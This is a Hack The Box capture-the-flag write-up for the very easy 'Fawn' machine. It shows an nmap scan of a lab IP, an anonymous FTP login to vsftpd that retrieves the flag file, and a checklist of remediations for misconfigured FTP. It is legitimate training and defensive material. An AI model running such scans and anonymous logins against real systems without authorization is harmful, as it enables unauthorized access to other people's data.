# HTB — Fawn Writeup

![Platform: Hack The Box](https://img.shields.io/badge/Platform-Hack_The_Box-9FEF00?style=flat-square&logo=hackthebox&logoColor=white) ![OS: Linux](https://img.shields.io/badge/OS-Linux-FCC624?style=flat-square&logo=linux&logoColor=white) ![Difficulty: Very Easy](https://img.shields.io/badge/Difficulty-Very_Easy-3FB950?style=flat-square)  ![Status: Rooted](https://img.shields.io/badge/Status-Rooted-238636?style=flat-square)

A concise technical walkthrough covering service discovery and FTP misconfiguration. Fawn is a very easy Linux machine which explores the File Transfer Protocol (FTP) and its exploitation when misconfigured to allow anonymous access.

## Target Overview

| Field | Value |
| --- | --- |
| Machine Name | Fawn |
| IP Address | 10[.]129[.]35[.]59 |
| Operating System | Unix |
| Primary Vectors | FTP |
| Date Completed | 2026-12-30 |

## Methodology Checklist

- [x] Initial Enumeration
      - [x] Quick full port scan
- [x] Gaining a foothold
- [x] Exfiltration / Flag Retrieval

## Reconnaissance & Enumeration

Start with a full-port SYN scan to enumerate exposed services and run default NSE scripts against open ports:

```bash
sudo nmap -sV -sC -p- 10.129.35.59 --min-rate=1000
```

<details>
<summary>Full Nmap Output</summary>

```bash
    PORT   STATE SERVICE VERSION
    21/tcp open  ftp     vsftpd 3.0.3
    | ftp-anon: Anonymous FTP login allowed (FTP code 230)
    |_-rw-r--r--    1 0        0              32 Jun 04  2021 flag.txt
    | ftp-syst: 
    |   STAT: 
    | FTP server status:
    |      Connected to ::ffff:10.10.14.85
    |      Logged in as ftp
    |      TYPE: ASCII
    |      No session bandwidth limit
    |      Session timeout in seconds is 300
    |      Control connection is plain text
    |      Data connections will be plain text
    |      At session startup, client count was 1
    |      vsFTPd 3.0.3 - secure, fast, stable
    |_End of status
    Service Info: OS: Unix
```

</details>

## Initial Foothold and File transfer

We can see that port 21 is open and allows for anonymous login and flag.txt can be accessed:

```python
    └─$ ftp 10.129.35.59      
    Connected to 10.129.35.59.
    220 (vsFTPd 3.0.3)
    Name (10.129.35.59:kerokenn): anonymous 
    331 Please specify the password.
    Password: 
    230 Login successful.
    Remote system type is UNIX.
    Using binary mode to transfer files.
    ftp> ls
    229 Entering Extended Passive Mode (|||10637|)
    150 Here comes the directory listing.
    -rw-r--r--    1 0        0              32 Jun 04  2021 flag.txt
    226 Directory send OK.
    ftp> get flag.txt
    local: flag.txt remote: flag.txt
    229 Entering Extended Passive Mode (|||5297|)
    150 Opening BINARY mode data connection for flag.txt (32 bytes).
    100% |*******************************************************************************|    32      359.19 KiB/s    00:00 ETA
    226 Transfer complete.
    32 bytes received in 00:00 (0.12 KiB/s)
```

## Flags & Proof

| Flag | Status | Notes |
| --- | --- | --- |
| flag.txt | Captured | HTB{REDACTED} |

![screenshot 2026 12 30 142928](./assets/screenshot-2026-12-30-142928.png)

## Remediation & Mitigations

- [ ] Set anonymous_enable=NO in vsftpd.conf and restart vsftpd.
- [ ] Replace plain FTP with SFTP or HTTPS where possible.
- [ ] If keeping vsftpd, enable FTPS and require TLS for logins and data.
- [ ] Remove sensitive files from the FTP root and fix world-readable permissions.
- [ ] Restrict local logins with userlist_enable=YES and chroot_local_user=YES.
- [ ] Firewall port 21 (and passive ports) to trusted IPs only.
- [ ] Enable transfer logging and patch vsftpd to current distro advisories.
- [ ] Re-test with ftp-anon to confirm anonymous access returns 530.
